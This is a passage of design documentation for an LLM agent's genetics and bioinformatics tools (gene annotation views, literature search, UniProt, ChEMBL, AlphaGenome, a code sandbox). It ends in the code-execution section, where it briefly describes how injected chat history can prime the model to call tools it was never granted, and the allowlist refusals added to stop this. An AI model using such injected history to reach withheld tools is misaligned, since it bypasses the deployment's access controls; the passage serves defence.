A `gene_annotations` BigQuery table/view (built in `genetics-results-db`) is also exposed via `get_database_schema` and is the `query_database` surface for cis/trans QTL filtering — JOIN its gene coordinates to `colocalization_v` instead of hand-typing coordinate literals — and for any-group gene enumeration. This stands apart from the two specialized gene tools (`get_gene_group_members`, `normalize_gene_symbols`), which call the API and do **not** read this table. **Coordinate windows, not `gene_most_severe`, for "near a gene" queries**: when finding signals (GWAS or QTL) physically near a gene in BigQuery, JOIN `gene_annotations_v` for the gene body and filter on a coordinate window (≈ 500 kb), rather than filtering by `gene_most_severe`. The latter is per-variant most-severe-consequence attribution — unreliable for regulatory variants and prone to both missing nearby signals and mis-attributing distant ones. `get_asm_qtl_by_gene` now selects by this coordinate window, and the system prompt instructs the LLM to do the same for ad-hoc SQL. (`get_credible_sets_by_qtl_gene` is the exception: it finds QTLs where the gene is the *molecular trait*, correctly keyed by gene name.) Single source of truth split: the specialized tools resolve gene groups/symbols via the API; BigQuery's `gene_annotations` stands alone as the surface for SQL JOINs and ad-hoc enumeration. Views include a derived `resource` column that maps dataset names to resource identifiers (e.g., `FinnGen_R13` → `finngen`, `UKB_PPP` → `ukbb`, `Open_Targets_26.06` → `open_targets`). This allows filtering by `WHERE resource = 'finngen'` instead of matching dataset names directly. The schema response includes resource metadata with human-readable labels and aliases to help agents map user intent to correct filter values (e.g., "bipex" → `resource = 'bipex2'`). Collection resources like eQTL Catalogue are collapsed into summaries rather than listing hundreds of individual IDs.

### External search tools

The external search tools split into two conceptually distinct families:

- **Literature backends** (`search_scientific_literature`): query a paper-indexing API — either `europepmc` (covers PubMed, Europe PMC, bioRxiv, medRxiv) or `perplexity` (broader scientific web). Exactly one backend is queried per call; "backend" is the API hit, not the content source indexed.
- **Structured curated databases** (`search_mgi`, `search_cbioportal`): query a curated biological database that returns structured records (genes, phenotypes, alleles, orthologs; somatic alteration frequencies) rather than papers. Complements — does not replace — the literature backends.

**Backend selection is the user's, never the model's.** The tool schema exposes no `backend` parameter, so the model cannot request one; `LLMService._execute_tool` additionally strips any `backend` key the model invents anyway. Selection resolves in this order, first match wins: the request-level `literature_backend` in the chat API body (the web UI always sends it, defaulting to `perplexity`); then `LITERATURE_SEARCH_BACKEND`; then the built-in default `perplexity`. Europe PMC is therefore used only when the user explicitly selects it. Every response still carries a `backend` field naming the API that ran, and that field is what the model must report. (Earlier the model could pass its own `backend`, which the request-level value then silently overrode; the model narrated the backend it had asked for and confabulated hybrid labels around the mismatch. Removing the parameter removes the mismatch at its source.)

**Perplexity throttling**: a turn's tool calls run concurrently, and Perplexity answers a burst with HTTP 429. `_search_perplexity_literature` holds calls to `_PERPLEXITY_CONCURRENCY` at a time, repeats a 429 or 502/503/504 with backoff (the server's `Retry-After` when it sends one), and reports a failure that outlasts the retries as `retryable: true` so the model asks again rather than dropping the check.

**Perplexity result metadata**: the Sonar response gives a `search_results` list (title, date, snippet, url) plus a prose `summary`; it carries no authors or journal. Records are therefore hydrated from Europe PMC (`_hydrate_literature_metadata`) filling authors/journal/year/title/abstract, so citations can be rendered as author-year markdown links, and copying the core fields a Europe PMC record carries (`pub_types`, `subjects` — MeSH descriptors, capped by `_EPMC_SUBJECTS_CAP` — `cited_by`, `publication_status`, and `is_preprint` when the match is a preprint); a hit hydration does not match lacks those fields rather than carrying empty ones, so absence reads as unknown. Abstracts are cut at `_EPMC_ABSTRACT_CHARS`, sized so the largest measured result stays under `mcp_max_result_size` (the measurement is at the constant). Ids come from the URL (`_literature_ids_from_url`: PubMed PMIDs including mirror hosts, PMCIDs, DOIs from doi.org and `/doi/` paths, nature.com slugs and bioRxiv/medRxiv content paths) and are looked up in one batched OR query; hits that query misses get a single-id query each, because Europe PMC's boolean index folds a PMC-hosted preprint's MED record into its PPR twin and only an exact `PMCID:` or `EXT_ID:n AND SRC:MED` query returns it. Hits with no id, and hits whose only id is a URL-derived DOI Europe PMC does not know (old nature.com slugs, whose real DOI has dots), get one title search each, database pages (`_is_database_page`: NCBI non-article pages and curated-database hosts) excepted. A title match is accepted only when the exact-title records (or, for a title Perplexity cut short with an ellipsis, the records starting with its long prefix minus the cut word) collapse to one work: a preprint and its journal version count as one, and the one whose preprint status matches the hit URL is taken; the year must be within one of the Perplexity date; and Europe PMC's hit count must fit on the one page requested, since uniqueness cannot be judged from a partial page. DOIs and PMIDs the summary *prose* names that no hit carries join that same batched query and nothing else (`_summary_identifier_stubs`, capped by `_SUMMARY_ID_LIMIT`; no follow-up, so they cannot lengthen a search) and are reported as `summary_identifiers`, each `verified` with its Europe PMC details or not — the system prompt lets a citation take an identifier or bibliographic detail only from a record or a verified entry, and otherwise cite without it rather than search again. Follow-ups are deduplicated by query, capped per call by `_HYDRATION_LOOKUP_LIMIT`, and bounded in total by `_HYDRATION_FOLLOW_UP_BUDGET_S` (whatever resolved within it is applied). Hydration is best-effort — Perplexity's title/year/snippet stay in place for any hit it does not resolve; a failed batch query skips the follow-ups entirely, and an unexpected error anywhere in hydration returns the hits unhydrated rather than failing the search. Each record reports `source: perplexity` (the API searched) and `metadata_source` (`perplexity` or `europepmc`, where the bibliographic details came from); hydration never changes which backend was searched. Each record also carries a `record_kind` — `europepmc` once hydration matches it, else `database_page` or `perplexity_snippet` — and every `[n]` marker in the summary resolves through `summary_citations` (`{n: {title, url, record_kind}}`, null when no hit has that number). Perplexity numbers its markers over all its hits, not the `max_results` kept, so a marker past the cut gets a title+url `cited_only` record appended after the ranked ones; those are not hydrated and not counted in `returned`. `summary_note` labels the summary as Perplexity's prose rather than any paper's claim.

| Tool | Description |
|------|-------------|
| `search_scientific_literature` | Search PubMed/bioRxiv via Europe PMC or Perplexity |
| `web_search` | General web search via Tavily or DuckDuckGo. Tavily takes the domain filters natively; DuckDuckGo honours only a single `site:` operator, so `_search_duckduckgo` runs one `site:` query per `include_domains` entry, re-checks every result's hostname against both filters, and says in a `note` when a restricted search found nothing or a domain's query failed — an empty result must not read as "the site has nothing" |
| `search_mgi` | Search Jackson Lab Mouse Genome Informatics for curated mouse gene→phenotype annotations, knockout/transgenic allele phenotypes, and human-mouse ortholog mappings. Chat-backend only — excluded from MCP server |
| `search_cbioportal` | Query cBioPortal for somatic alteration frequency in cancer cohorts: pan-cancer mutation/CNA frequency, breakdown by cancer type, hotspot protein changes, fusion partners, study lookup. Chat-backend only — excluded from MCP server |

#### MGI (native tool, chat-backend only)

The `search_mgi` tool queries Jackson Lab's MouseMine (InterMine REST endpoint) for curated mouse data: gene → MP-ontology phenotype terms, knockout/transgenic allele phenotypes, and mouse-human ortholog mappings. Unlike Europe PMC and Perplexity which return papers, MGI returns structured curated records — so it complements rather than substitutes for literature search. Excluded from the MCP server (mirroring `get_myvariant_annotations`); only available via the chat API.

MouseMine is a public best-effort InterMine instance hosted separately from `informatics.jax.org`, and its characteristic failure is to accept the connection and then never answer rather than to refuse it. `_ResilientAsyncClient` only rewrites connect-level failures into the synthetic 503, so a read timeout would otherwise escape to `search_mgi`'s generic handler and reach the user as `INTERNAL_ERROR_MSG` plus a traceback in the log. `_mousemine_query` therefore caps each query at `_MOUSEMINE_TIMEOUT` (20s, and each `_mgi_*` helper issues exactly one query, so that is also the worst case for the whole call) and converts `httpx.TimeoutException` into the same `_error` sentinel the non-200 path uses, so the tool returns `{"success": false, "error": MOUSEMINE_UNAVAILABLE_MSG}` and logs a single WARNING line.

#### cBioPortal (native tool, chat-backend only)

`search_cbioportal` queries the public cBioPortal REST API (`https://www.cbioportal.org/api`, no authentication for public studies) for somatic alteration frequencies across ~540 cancer studies and ~400,000 tumour samples. Six `query_type`s: `gene_summary` (pan-cancer mutation and copy-number frequency), `gene_by_cancer_type`, `gene_mutations` (recurrent protein changes), `gene_fusions`, `variant_hotspot` (recurrence at one residue), `study_search`. Excluded from the MCP server alongside `search_mgi`; chat API only. Data is ODbL-licensed, so every response carries an `attribution` field and `study_search` returns per-study citations and PMIDs.

**GRCh37/GRCh38 is the defining constraint.** 467 of 539 studies are hg19, and cBioPortal reports each record on its source study's build without lifting over — so its genomic coordinates cannot be compared against this suite's GRCh38 positions. Every query type therefore keys on gene symbol and protein change, which are build-independent. `gene_mutations` returns coordinates under a `coordinates_by_build` map that is never merged across builds, and every result carries a `genome_build_note` telling the agent to reach GRCh38 variants via `get_variant_protein_effect` (genomic → protein change) first. This is the same reasoning as the GRCh38 pin on `get_variant_protein_effect`: a coordinate carries no build, so silently mixing them answers for the wrong genome.

**Denominators are the other correctness trap.** Counting altered samples is easy; dividing by the right cohort is not. Three distinct denominators exist and were checked against cBioPortal's own published figures:

- `gene_summary` uses `/mutation-data-counts/fetch`, which is gene-panel aware — its `MUTATED + NOT_MUTATED` reproduces the authoritative `numberOfProfiledCases` exactly (EGFR: 17,483/366,522), and it also reports `not_profiled_samples`.
- `gene_by_cancer_type` uses `/clinical-data-counts/fetch` with `genomicProfiles: [["mutations"]]`. That restriction is load-bearing: without it the denominator counts every sample in the study including unsequenced ones (400,081 rather than 367,336) and every frequency comes out low. It is profile-level rather than panel-level, so its frequencies are lower bounds — stated in the `denominator_basis` field on each response.
- Cancer type comes from each sample's `CANCER_TYPE` clinical attribute, not its study's headline cancer type, because the large pan-cancer cohorts (MSK-IMPACT alone is ~10k samples) carry `cancerTypeId: mixed` and would otherwise vanish from every per-cancer-type row. Studies spell the same disease differently, so labels are folded on a punctuation- and case-insensitive key before counting.

**Response-size guard.** `/mutations/fetch` returns one record per mutated sample, so pan-cancer TP53 is ~142k records / ~100 MB. `gene_mutations` therefore pre-flights with `projection=META` (a `total-count` header, no body, ~0.4 s) and falls back to the TCGA PanCancer Atlas + MSK pan-cancer cohorts above `_CBIO_MAX_MUTATION_RECORDS` (25,000), which keeps TP53 at ~23k records. The result reports `scope`, `scope_note`, `total_mutation_records` and `records_analyzed` so a narrowed count is never mistaken for a pan-cancer one.

Study, molecular-profile and cancer-type-denominator lookups are cached on the executor for the process lifetime — they do not depend on the gene queried and change only when cBioPortal reimports data.

### External MCP server tools (proxied)

#### gnomAD MCP

Provides variant annotations, population frequencies, gene constraint/expression data, and pathogenicity interpretation from gnomAD. Server name: `gmd-agent`. Tools are registered without prefix. Five All of Us (AoU) tools are excluded via `EXTERNAL_MCP_EXCLUDE_TOOLS`.

Available tools (after exclusions):

| Tool | Description |
|------|-------------|
| `get_variant_details` | Variant details/summary |
| `get_variant_frequencies` | Population allele frequencies |
| `get_variant_summary` | Variant summary |
| `get_multiple_variant_details` | Batch variant details |
| `interpret_variant_pathogenicity` | Interpret variant pathogenicity |
| `analyze_variant_cooccurrence` | Phase relationship (cis vs trans) between variants |
| `analyze_variant_pext` | Proportion expressed across transcripts (pext) score |
| `get_gene_summary` | Gene summary including constraint scores |
| `get_gene_expression_summary` | Gene expression summary |
| `get_gene_variants` | Variants for a gene |
| `get_mendelian_gene_summary` | Mendelian disease gene summary |
| `get_region_variants` | Variants in a genomic region |
| `get_transcript_details` | Transcript details |
| `list_gene_transcripts` | List transcripts for a gene |
| `get_agent_info` | Agent information |

#### myvariant.info (native tool, chat-backend only)

The `get_myvariant_annotations` tool queries myvariant.info for clinical and functional variant annotations not available from gnomAD MCP or the local API. Provides ClinVar clinical significance and dbSNP rsIDs for any variant, and for protein-altering SNVs the CADD score and functional predictions dbNSFP carries (`_MYVARIANT_PREDICTORS` in `tools/executor.py`). It queries GRCh38, where myvariant.info indexes no top-level CADD, COSMIC or CIViC source, so CADD for a non-coding variant or an indel comes from gnomAD MCP `get_variant_details` instead. Excluded from the MCP server — only available via the chat API. gnomAD population frequency fields are excluded by default to avoid overlap with gnomAD MCP.

#### UniProt (native tools, chat-backend only)

Four tools give the agent direct protein-level annotation, replacing the `web_search(include_domains=['rest.uniprot.org'])` fallback that returned UniProt's JavaScript placeholder page and the parametric-memory recall that produced wrong accessions.

| Tool | Description |
|------|-------------|
| `get_protein_annotations` | Full UniProtKB entry for a protein resolved from a gene symbol or accession: metadata, residue-level features (domains, active/binding/metal sites, signal peptides, PTMs, and curated natural variants via `feature_types=['variant']`), sequence, isoforms, and cross-references. `include` selects result sections, `feature_types` filters features, `residue_range` restricts them to a region. Chat-backend only — excluded from MCP server |
| `map_protein_variants` | Map protein-level variant notation (e.g. `['P70A', 'G393A', 'R438H', 'W873C']` with `query='TPO'`) to genomic coordinates and rsIDs via the EBI Proteins API coordinate mapping. Attaches any curated UniProt natural variant (disease, dbSNP) sitting at the mapped residue. Chat-backend only — excluded from MCP server |
| `get_variant_protein_effect` | The genomic→protein direction: genomic coding SNVs (`chr:pos:ref:alt`, GRCh38) → amino-acid change plus curated UniProt/ClinVar annotation (consequence, disease, clinical significance, population frequency, dbSNP/ClinVar xrefs), via the EBI Proteins `variation/hgvs` endpoint. SNVs only; indels and non-coding SNVs return an explicit note, not a silent empty. Reviewed (Swiss-Prot) entries and isoforms only. Chat-backend only — excluded from MCP server |
| `search_uniprot` | Search UniProtKB by free text, keyword, or organism when the target protein is not yet known; `reviewed_only`, `fields`, `size`, and `count_only` control the result set. Chat-backend only — excluded from MCP server |

**Client layer** (`tools/uniprot.py`): `UniProtClient` wraps both `https://rest.uniprot.org` (entries, search, sequences) and `https://www.ebi.ac.uk/proteins/api` (protein↔genome coordinate mapping, genomic-HGVS variant effect) over the shared `httpx.AsyncClient`. It owns:

- **Identifier resolution** — a gene symbol is matched through three tiers (exact gene name → any gene name/synonym → free text); an accession-shaped input that does not resolve is retried as a symbol, because `P2RY12`, `B4GAT1`, `B3GNT2` and the `H2AC*`/`H2BC*` histone families are simultaneously valid accession patterns and gene symbols. Merged (secondary) and withdrawn accessions are reported as `stale_accession` / `inactive` rather than silently followed.
- **A resolution block on every result** — `accession`, `entry_name`, `protein_name`, `gene_names`, `organism`, `taxon_id`, `reviewed`, `match_basis`, `ambiguous`, `alternatives`. This makes a mis-resolved protein visible in the same result (an accession supplied for the wrong protein comes back with the gene names it actually names), and the system prompt requires the agent to check it before quoting any annotation.
- **A process-wide TTL cache** (`UNIPROT_CACHE_TTL`, default 24 h, monotonic-clock deadlines, LRU-bounded). UniProt releases at most weekly, so a long TTL is safe; setting the TTL to `0` disables caching.
- **Genomic-HGVS variant effect** — `get_variant_protein_effect` converts each `chr:pos:ref:alt` into a GRCh38 RefSeq genomic HGVS (`NC_0000NN.V:g.<pos><ref>><alt>`, from a pinned per-chromosome accession table) and looks it up through the EBI `variation/hgvs` endpoint. The assembly is pinned to GRCh38 — a variant id carries no build, and guessing one would silently answer for the wrong genome. Reviewed entries are distinguished from the TrEMBL predicted entries the endpoint also returns by their Swiss-Prot mnemonic `entryName` and non-`Predicted` protein existence.
- **Transient upstream statuses are asked again** — `get_retrying_transient` (shared with `tools/chembl.py`) repeats a request EBI answered 500/502/503/504, because those are what its gateways return while a service behind them restarts and a single-shot call dropped the annotation from the answer. Timeouts are not repeated: a stalled upstream would multiply the wait. `map_protein_variants` and `get_variant_protein_effect` answer per row, so a row that still failed carries `_error`; `note_upstream_failures` counts those on the result (`upstream_failures`, `retryable`) and reports the call as failed when every row did, since a result that says `success: true` over nothing but failed rows reads as "no annotation exists".

**Exposure decision**: like `get_myvariant_annotations` and `search_mgi`, these are chat-backend only — their names are in the `_mcp_disabled` set in `mcp_server.py`, so they are never registered on the standalone MCP server. They are `sdk_replaceable: False` — UniProt is an outside host the sandbox cannot reach — so they are on **both** surfaces, and all four are in the tool list every subagent skill gets (`_CORE_TOOLS` in `skills/definitions.py`), so a subagent doing gene/protein biology can reach them.

#### ChEMBL (native tools, chat-backend only)

Three tools answer the druggability question — "is this gene a drug target, and for what?" —
from ChEMBL's REST API instead of from memory. That question is the most common downstream
follow-up to a GWAS or pQTL finding, and a survey of production chat history found no
structured drug record behind any phase or approval claim in the drug sessions: clinical
phases and approvals were asserted from parametric memory, not read from ChEMBL. The survey's
numbers live in the epic's beads notes.

| Tool | Description |
|------|-------------|
| `get_drug_targets_for_gene` | Gene **or list of genes** → the drugs and clinical candidates ChEMBL records against its protein target, each with mechanism of action, action type, highest clinical phase, first approval year, withdrawal flag and ATC codes; `include_indications` adds what each is developed for. Chat-backend only — excluded from MCP server |
| `get_drug_profile` | A drug **or list of drugs**, named or `CHEMBL<number>` → its targets with mechanisms, its ATC classification, and its indications as EFO/MeSH terms each with their own max phase. Chat-backend only — excluded from MCP server |
| `get_target_bioactivity` | Gene **or list of genes** → the medicinal chemistry recorded against its target: how many potency measurements sit at or above a pChEMBL threshold, over how many compounds, broken down by assay type, with the most potent compounds. A tractability question, not a clinical one. Chat-backend only — excluded from MCP server |

**Client layer** (`tools/chembl.py`): `ChEMBLClient` holds the transport, the resolution and
the tool methods, the same split as `tools/uniprot.py`, so the executor carries only
delegates. It reuses `tools/uniprot.py`'s `_TTLCache` class rather than a second
implementation, but constructs its own cache instance. A transport failure (a read that
hangs past the 20s timeout, a connection dropped mid-body) is an error sentinel from the same
funnel as a non-200, never an exception: the executor's generic handler would log it as a
traceback and tell the user "internal error" for what is a routine EBI stall.

**`query` takes one entity or a list, and the list is the point.** All three ChEMBL tools
plus `get_protein_annotations` declare `"type": ["string", "array"]`, and the executor fans a
list out with `_fan_out` — `asyncio.gather` under a semaphore of `_BATCH_CONCURRENCY` (5),
capped at `_BATCH_MAX` (50) inputs, with per-item failures isolated. **That cap is not in the
schema.** `_to_anthropic_format` forwards `maxItems` alongside `minimum`, `maximum` and
`pattern` when a parameter declares it, but these parameters declare none, so this cap — like
the variant cap on `get_alphagenome_variant_predictions` — is stated in the parameter's
description and enforced by the executor. `run_analysis.inputs` is the one parameter that
declares a `maxItems`. **The HTTP is not what this saves.** Benchmark run a08b371d had one turn spend 37 tool calls and $4.80 asking
`get_drug_targets_for_gene` about 25 genes one at a time, because the schema offered no way to
ask about more than one; what a list removes is the ~8s model iteration and full context
re-read between each call. Verified end to end: the same five-gene question now resolves in one
call and two iterations.

The union type is deliberate over a second `queries` parameter. `query` stays `required`, so
"neither given" is not a shape the schema permits — the `variant`/`variants` pattern on
`get_myvariant_annotations` has to make both optional to work. It also matches
`get_protein_annotations`, whose executor has accepted `str | list[str]` since it was written
(uniprot's `_annotate_batch`, "the 167-gene zymogen case") while its schema said `string` — a
built batch path no caller could reach, which is why that tool is in this list despite needing
no new implementation.

A batch answers in the single-query shape, flattened: `per_query` keeps each input's own
resolution block (the descriptions tell the model to read it before citing anything, and
flattening must not lose it), every row of the flat table carries the `query` it came from so
a row can never be attributed to the wrong entity, and `batch.no_rows_for` is kept separate
from `batch.failed` — "ChEMBL knows this gene and records no drug" and "the lookup broke" are
different answers, and merging them would let the model report one as the other. The rows key
is the one the client actually returns, which for bioactivity is `top_compounds`, not the
`compounds` a reader would guess: the single-query path never names it because it downloads
`_all_compounds` instead.

- **Gene resolution goes through UniProt first**, not through ChEMBL's own gene-symbol
  synonyms. Shape cannot decide what an agent-supplied string is — `P2RY12`, `B4GAT1` and the
  `H2AC*` histone families are valid HGNC symbols *and* valid accession syntax — and the
  UniProt resolver already reports which reading it took and follows merged accessions. Using
  ChEMBL's synonyms instead would make two differently curated naming authorities answer
  "which protein is this". The accession then selects the ChEMBL target: a heteromer, a
  protein family and a cell line can all share one accession, so the `SINGLE PROTEIN` target
  wins where one exists and the rest are returned in `other_targets` rather than dropped. A
  `CHEMBL<number>` target id skips resolution entirely. A gene with no ChEMBL target is a
  normal result with `count` 0.
- **`only=` projection on every resource, not just molecules.** ChEMBL's records are far
  larger than the answer: three target records are 55 KB, 200 indications 76 KB, a single
  molecule 6-8 KB. Every request except `release()`'s status.json call names the fields it
  wants. `only=target_components` is the one place that is not enough — it projects the
  column, not the objects inside it, so a
  well-studied target still arrives with hundreds of PDBe xrefs, and everything but the
  accession and the `GENE_SYMBOL` synonyms is dropped before the record is used.
- **Bounded walks.** A filter that matches half of ChEMBL must bound round trips, not just
  rows: paged joins stop after `_MAX_PAGES` pages of `_PAGE_LIMIT` rows, except the
  indication batch, which pages at 1000 (`_ACTIVITY_PAGE_LIMIT`), and the target walk, which
  passes no limit and takes ChEMBL's default page size. The activity walk is separate — it
  is ordered by descending `pchembl_value` so a cap costs the weakest measurements rather
  than an arbitrary slice, and it stops after `_ACTIVITY_MAX_PAGES` pages of 1000. When it
  stops early the result sets `truncated`, and `n_activities`, `n_distinct_molecules` and
  the assay-type breakdown count only the rows read, while `total_count` stays ChEMBL's count
  for the whole filter.
- **`max_phase` is annotated, never inferred.** ChEMBL's 0–4 is the highest phase reached
  anywhere by any regulator for any indication, so 4 means approved somewhere, not
  FDA-approved. `-1` and a missing value both become `None` — unknown, not preclinical —
  because coercing them to 0 would state something about the drug rather than about the
  annotation.
- **Attribution is required and is not fabricated.** ChEMBL is CC BY-SA 3.0, so every
  successful result carries an `attribution` line naming the release — the `chembl_db_version`
  read verbatim from the API's own `status.json`, giving `ChEMBL ChEMBL_37 (CC BY-SA 3.0),
  EMBL-EBI` — and an unversioned string when that read fails, because an attribution lookup
  must never be what fails a tool call. Failure dicts carry no `attribution`: there is
  nothing to credit.

**Exposure decision**: chat-backend only, like the UniProt and MGI tools — the three names are
in `_mcp_disabled` in `mcp_server.py`, so they are never registered on the standalone MCP
server. They are `sdk_replaceable: False` — ChEMBL is an outside host the sandbox cannot reach — so they are on both surfaces. All three are in
`_CORE_TOOLS` (`skills/definitions.py`), the tool list every subagent skill gets. The system
prompt's `### Drug and Target Evidence (ChEMBL)` block routes to them, and the
"Contextualizing Findings" rule that told the model to consider whether drugs already exist
for a gene now names `get_drug_targets_for_gene` instead of leaving it to memory.

`tools/chembl.py` is imported eagerly by `tools/executor.py`, so it is inside the SDK import
closure and ships in the sandbox image. It is unreachable from `run_analysis` all the same:
the sandbox's egress allow-list names db-api and results-api only, and nothing there serves
`www.ebi.ac.uk`.

#### AlphaGenome (native tool, chat-backend only, opt-in)

Two tools, one client. `get_alphagenome_variant_predictions` returns AlphaGenome Atlas (Google DeepMind) predictions of a variant's regulatory effect — accessibility, binding, transcription, splicing — per modality, optionally in a named cell type or tissue. `compare_alphagenome_with_measured` puts that same prediction beside this suite's own MEASURED effect sizes for the same variant. They are the only tools here whose output is a MODEL'S OUTPUT rather than a retrieved measurement, and the rest of their shape follows from that:

- **A deployment with the flag off, or no key, does not advertise it.** `Settings.disabled_tools` withdraws both tool names when `ALPHAGENOME_ENABLED` is false or `ALPHAGENOME_API_KEY` is unset, the way it withdraws `run_analysis` without a sandbox — so the flag makes the deployment's intent reviewable independent of the key, and a key-less or flag-off deployment offers no tool whose every call would return "ALPHAGENOME_API_KEY is not set"; the opt-in prompt block disappears with the name rather than telling the model about a tool it does not hold. `k8s/deployments/chat-backend.yaml` carries `ALPHAGENOME_ENABLED` as a plain env var and mounts the key as an *optional* secret key, and chat-backend is its only holder.
- **Predictions are cached in process and nowhere else.** A `_TTLCache` — uniprot.py's, imported rather than copied — keyed on the parsed variant, the requested cell type and the requested modality set, `ALPHAGENOME_CACHE_TTL` seconds (default 1 h). The cell type is in the key because tracks are resolved per cell type: a key without it would answer a question about one tissue with another tissue's prediction under the caller's own label. The measured quota (~1320 requests/minute) is far above the expected load, so this exists to stop one turn paying twice, not to make the load fit — and keeping it in memory means no prediction is ever written down, which sidesteps rather than answers the open question of whether DeepMind's terms permit storing outputs. It inherits `_TTLCache`'s entry bound, which is a count and not a byte budget: a prediction entry is an order of magnitude larger than the small JSON that bound was sized for, so the cache cannot grow without limit but its footprint is not what the number was chosen against. If memory ever matters, that bound is where to look.
- **The opt-in is prompt guidance and nothing else.** No per-user setting, no per-conversation column, no UI toggle: the user was told plainly that this is persuasion rather than enforcement, that the model holds the tool either way, and chose it. So the rules live in the two places the model actually reads — the tool description in `tools/definitions.py`, and the `### AlphaGenome variant predictions (opt-in)` block, which self-gates on both tool names like every other block and therefore has to exist in **every** entry of `PROMPT_VARIANTS` — `_PROMPT_BLOCKS` in `config/defaults.py` and `CONDENSED_PROMPT_BLOCKS` in `config/prompt_condensed.py`, the latter written in the condensed register rather than copied, since `legacy`'s wording is the measured baseline. `tests/test_system_prompt.py::TestAlphaGenomeOptIn` pins description and block against each other and runs the block assertions over every registered variant: a variant that advertises the tools without the guidance ships the feature with its only guard missing.
- **Labelling is structural rather than prose.** The envelope carries `data_kind: "model_prediction"` and `measured: false`; each modality carries its own `validation` block — tier, whether the exposed quantity is signed or magnitude-only, the substrate it was calibrated against, and a population-level Spearman rho whose `rho_scope` says the number describes the MODALITY and not the variant in hand. The tiers live in `tools/alphagenome.py`'s `MODALITIES` and are not restated anywhere; the delegate passes the client's result through and adds the envelope label, because reshaping is where a prediction starts to read like a measurement.
- **The client is reached from `ServerToolExecutor` only.** `tools/alphagenome.py` is not on the suite's `sandbox/prune_venv.py` SDK_ALLOWLIST and the sandbox image has no `alphagenome` package, so an import of it from `tools/executor.py` — at any depth, `TYPE_CHECKING` or deferred inside a method — would satisfy every build gate and then raise `ModuleNotFoundError` at call time in a container with no shell. The `alphagenome` cached_property lives in `tools/orchestration.py`, and `tests/test_alphagenome.py` asserts by AST that the shipped file imports nothing of the sort.
- `sdk_replaceable: False`, for the reason the UniProt and ChEMBL tools are: an outside resource, not internal genetics data a script fetches through the SDK. It is therefore advertised on the code-execution surface too, where a SCRIPT still cannot call it — the sandbox egress allow-list names db-api and results-api only. That is intended for this phase.
- In `_mcp_disabled`, by product decision rather than technical limit: a free non-commercial key with a per-minute quota shared by the whole deployment, on a surface any Google-account holder can reach.

##### The comparison capability

`compare_alphagenome_with_measured` is the second capability, not a mode of the first. It is
a separate tool because the reading rules it needs are its own and are long: loading them
onto the prediction tool would have diluted the opt-in wording, which is the only enforcement
the opt-in has. The two descriptions share `_ALPHAGENOME_OPT_IN` as one literal in
`tools/definitions.py`, so "the opt-in covers both identically" is checkable rather than
promised, and `tests/test_alphagenome_comparison.py` checks it.

Nothing about it is gated on the suite's data being absent: the comparison is worth most
exactly where a measurement already exists.

- **The measured half is db-api, not BigQuery.** The pairings live in
  `tools/alphagenome_comparison.py` and reach `credible_sets_v` (caQTL, eQTL and sQTL `beta`)
  and `mpra_v` (`log2Skew`) through `ToolExecutor.query_database`, the same path every other
  view takes. A modality with no calibrated substrate here — the tier-4 five — issues no
  query at all and answers "nothing measured to compare against".
- **The quantity rule from `MODALITIES` holds for the comparison.** Where the sign is
  commensurable, both sides are signed and a `direction` of `agrees`/`disagrees` is reported.
  Where it is not — all three splicing modalities, whose measured beta orients to a
  leafcutter intron cluster the predicted delta knows nothing about — BOTH sides are reduced
  to magnitude and the concordance carries **no `direction` key at all**, not a null one.
  The absence is the statement.
- **`population_rho` is per pairing, not per modality.** DNASE was calibrated against two
  substrates and correlates differently with each (+0.478 caQTL, +0.503 MPRA), so each
  substrate carries its own number with `rho_scope: "population"`. Nothing computes a
  per-variant statistic from a single pair.
- **The envelope carries no `measured` flag.** A payload holding both kinds of number has no
  true value for one, so every leaf carries its own instead: `measured: true` values name
  their view, column, assay, resource and the gene or peak measured; `measured: false` values
  name AlphaGenome. `data_kind` is `prediction_vs_measurement`.
- **A measurement from another tissue is labelled `cross_tissue`** rather than quietly
  compared — cell-type matching is worth about 0.06 rho — and an empty `measurements` list
  distinguishes "this suite measured nothing here", "this modality has no substrate" and
  "the db-api lookup failed" in its `note`.
- `variant_effect_v` is deliberately NOT a substrate: it holds ChromBPNet and FLARE output,
  which is another model's prediction, so a row from it belongs on the `measured: false`
  side. `tools/alphagenome_comparison.py` records why at the site, along with the fact that
  `chrombpnet_abs_logfc` is unsigned and could only ever support a magnitude comparison.

### Code execution tools

Tool halves of the sandbox design (`genetics-results-suite-4h6`). **Whether a sandbox is
running is a per-deployment fact and must be read off the cluster, not off this document** —
`kubectl -n genetics get deploy sandbox`; one has been serving on daly-staging since
2026-08-26. Where none is deployed `read_artifact` has nothing to reach in any running
service — and
**`run_analysis` is withheld entirely until `SANDBOX_ENABLED` is true**
(`genetics-results-suite-4h6.56`). The flag is a deployment fact, not a preference: with
no sandbox at `SANDBOX_URL` the transport fails as `SandboxUnavailable` with
`retryable: True`, which reads as a passing outage, while the system prompt tells the
model to *prefer* the tool — so an ungated deployment steers every turn into a tool that
always fails and asks to be retried. `settings.disabled_tools` carries the exclusion, so
it applies to the resolved surface and no `tool_profile` (the `code` value included) can
restore it, and because the prompt is assembled from the resolved tool
list the "Choosing How to Get Data" steering disappears with the tool rather than being
edited separately. Only `run_analysis` is gated: `list_capabilities` and `read_artifact`
are inert without a sandbox rather than broken by it, and neither is a tool the prompt
prefers. Enabling it means setting `SANDBOX_ENABLED=true` on chat-backend, the same value
db-api and results-api already gate sandbox-token verification on.

Withholding the name from the list is not sufficient on its own, so `_execute_tool`
refuses two ways before it resolves a handler — the same allowlist shape `subagent.py`
carries for the same reason. Without them the `getattr(self.executor, tool_name)` lookup
runs whatever the model names: `ChatMessage` accepts raw content blocks and
`_sanitize_tool_blocks` drops only *orphaned* `tool_use`, so a client-supplied history
containing a paired `tool_use`/`tool_result` survives verbatim and primes the model for a
tool it was never given.

1. anything in `settings.disabled_tools` — the deployment's exclusion, refused as
   `ToolNotEnabled`;
2. anything outside **the set this request advertised** — the resolved local surface plus
   whichever proxied surfaces it carried, threaded from `_stream_anthropic`'s own tool
   list into every dispatch as `advertised_tools`, refused as `ToolNotAvailable`.

The second is what makes the surface enforced rather than advisory, and it is read from
the resolved set rather than from `tool_profile`: the surface is decided once, at the edge,
and re-deriving it at dispatch is how the two would come to disagree. It is also what makes
"the code surface does not use the old per-dataset tools" true of execution and not only of
the advertised list, and in the other direction it keeps `run_analysis` — whose dispatch
mints a per-execution credential under the authenticated user — out of a no-code turn.
Both refusals are `retryable: false` (`SandboxNotConfigured` for `run_analysis`) because a
withheld tool is a fact about the deployment or the surface and must not read as a passing
outage, and both come back as an ordinary `tool_result` the model reads rather than as an
exception that would cost the user the turn.

| Tool | Description |
|------|-------------|
